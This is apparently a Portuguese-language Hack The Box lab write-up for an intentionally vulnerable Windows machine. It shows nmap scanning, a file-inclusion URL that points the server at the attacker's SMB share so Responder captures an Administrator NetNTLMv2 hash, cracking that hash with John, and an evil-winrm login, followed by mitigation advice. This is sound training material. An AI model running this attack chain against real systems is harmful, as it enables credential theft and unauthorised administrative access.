* **Plataforma:** Hack The Box (Starting Point - Tier 1)
* **Sistema Operacional:** Windows
* **Dificuldade:** Muito Fácil

---

## 1. Reconhecimento e Conectividade

Após estabelecer a conexão via OpenVPN e iniciar a máquina alvo, foi realizada a enumeração inicial de portas e serviços através do `nmap`:

nmap -sC -sV <IP_DO_ALVO>

Resultados relevantes:
* 80/tcp open http: Servidor web rodando uma aplicação em PHP (redireciona para o domínio `unika.htb`).
* 5985/tcp open winrm: WinRM (Microsoft HTTPAPI httpd).

Para que possamos aceder ao domínio corretamente, adicionamos o registo no ficheiro `/etc/hosts`:

echo "<IP_DO_ALVO> unika.htb" | sudo tee -a /etc/hosts

---

## 2. Exploração (RFI + Captura de Hash NetNTLMv2)

Navegando pela aplicação web em `http://unika.htb`, identificamos um menu de seleção de idiomas que utiliza o parâmetro `page` na URL:

http://unika.htb/index.php?page=french.html

Isto indica um vetor potencial de **Remote File Inclusion (RFI)**. Como o servidor corre em Windows, podemos forçar uma autenticação SMB externa apontando o parâmetro para o IP da nossa máquina atacante (`tun0`).

### Passo 1: Iniciar o Responder
Na nossa máquina Kali, iniciamos o **Responder** a escutar na interface da VPN:

sudo responder -I tun0

### Passo 2: Disparar o Payload RFI
No navegador ou via curl, requisitamos a seguinte URL (substituindo pelo IP da vossa interface `tun0`):

http://unika.htb/index.php?page=//<SEU_IP_TUN0>/share

### Passo 3: Hash Capturado
O servidor Windows tentou autenticar-se automaticamente no nosso servidor SMB falso, permitindo que o Responder capturasse o hash **NetNTLMv2** do utilizador Administrador e o guardasse nos logs:

[SMB] NTLMv2-SSP Client   : <IP_DO_ALVO>
[SMB] NTLMv2-SSP Username : RESPONDER\Administrator
[SMB] NTLMv2-SSP Hash     : Administrator::RESPONDER:2a8458d25f182c99...

---

## 3. Quebra de Credenciais (Cracking)

Com o hash capturado, utilizamos o **John the Ripper** em conjunto com a wordlist `rockyou.txt` para descobrir a senha em texto claro:

sudo john --wordlist=/usr/share/wordlists/rockyou.txt /usr/share/responder/logs/SMB-NTLMv2-SSP-*.txt

Credencial obtida:
* Utilizador: `Administrator`
* Senha: `badminton`

---

## 4. Acesso Inicial e Pós-Exploração (WinRM)

Com a credencial administrativa validada e a porta `5985` aberta, efetuamos a ligação remota através do **Evil-WinRM**:

evil-winrm -i unika.htb -u Administrator -p badminton

Após explorar os diretórios e pastas dos utilizadores na máquina, verificamos que a flag de conclusão se encontrava no ambiente de trabalho do utilizador **`mike`**:

type C:\Users\mike\Desktop\flag.txt

---

## 🛡️ Medidas de Mitigação
1. Validação de Inputs: Implementar uma *whitelist* estrita para páginas permitidas em funções de inclusão de ficheiros (`include`/`require`), prevenindo RFI/LFI.
2. Bloqueio de Tráfego SMB Externo: Bloquear nas regras de firewall da rede as portas de saída SMB (445 e 139) para evitar o envio e captura de hashes NTLM para servidores externos.
